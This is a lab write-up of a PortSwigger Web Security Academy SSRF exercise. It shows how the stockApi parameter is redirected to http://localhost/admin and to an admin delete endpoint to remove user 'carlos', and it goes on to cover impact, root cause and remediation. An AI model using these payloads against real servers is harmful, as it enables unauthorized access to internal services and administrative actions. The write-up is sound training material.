# Server-Side Request Forgery Against the Local Server

## Training Environment

- **Platform:** PortSwigger Web Security Academy
- **Lab:** Basic SSRF against the local server
- **Difficulty:** Apprentice
- **Category:** Server-Side Request Forgery
- **Vulnerability:** SSRF
- **Status:** Solved

**Lab URL:** https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-localhost

**CVSS 3.1:** `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` — **9.1 Critical**

**Evidence:** [request](../evidence/lab-11-request.png)

> This report documents testing in an intentionally vulnerable training environment. It is not a real-world bug bounty finding.

---

## 1. Summary

The stock check feature fetches a URL supplied by the client in the `stockApi` parameter.

The server performs the request without validating the destination, allowing access to internal services.

Supplying `http://localhost/admin` returns the internal admin panel, and `http://localhost/admin/delete?username=carlos` deletes the user `carlos`.

---

## 2. Steps to Reproduce

### Step 1: Capture the Stock Check Request

On a product page, use the stock check feature and capture the request:

    POST /stock HTTP/2
    Content-Type: application/x-www-form-urlencoded

    stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1

### Step 2: Point to the Local Server

Send the request to Burp Repeater and replace the `stockApi` value:

    stockApi=http://localhost/admin

The response contains the internal admin panel.

### Step 3: Perform an Admin Action

Use the admin delete endpoint:

    stockApi=http://localhost/admin/delete?username=carlos

The user `carlos` is deleted and the lab is solved.

---

## 3. Expected Behavior

The server should only fetch URLs from an allowlist of trusted hosts and should not allow access to internal addresses.

---

## 4. Observed Behavior

The server fetches arbitrary URLs supplied by the client, including `localhost`.

---

## 5. Security Impact

### Confirmed Impact

An attacker can access internal-only services and perform administrative actions through the server.

### Potential Impact

Access to internal metadata services, internal APIs, and other services not exposed to the internet.

---

## 6. Root Cause

The application accepts a client-controlled URL and performs a server-side request without validating the destination.

---

## 7. Remediation

1. Validate the destination against an allowlist of trusted hosts.
2. Block access to internal IP ranges and `localhost`.
3. Do not return raw responses from internal services to the client.
4. Use a dedicated service with restricted network access for outbound requests.

---

## 8. Tools Used

- Burp Suite Community Edition
- Burp Repeater
- Web Browser
- PortSwigger Web Security Academy

---

## 9. Key Takeaways

- SSRF turns the server into a proxy for the attacker.
- `localhost` and internal IPs are common SSRF targets.
- Allowlisting destinations is more reliable than blocklisting.
- SSRF can reach services that are not exposed externally.

---

## 10. References

- [PortSwigger: SSRF](https://portswigger.net/web-security/ssrf)
- [OWASP: SSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
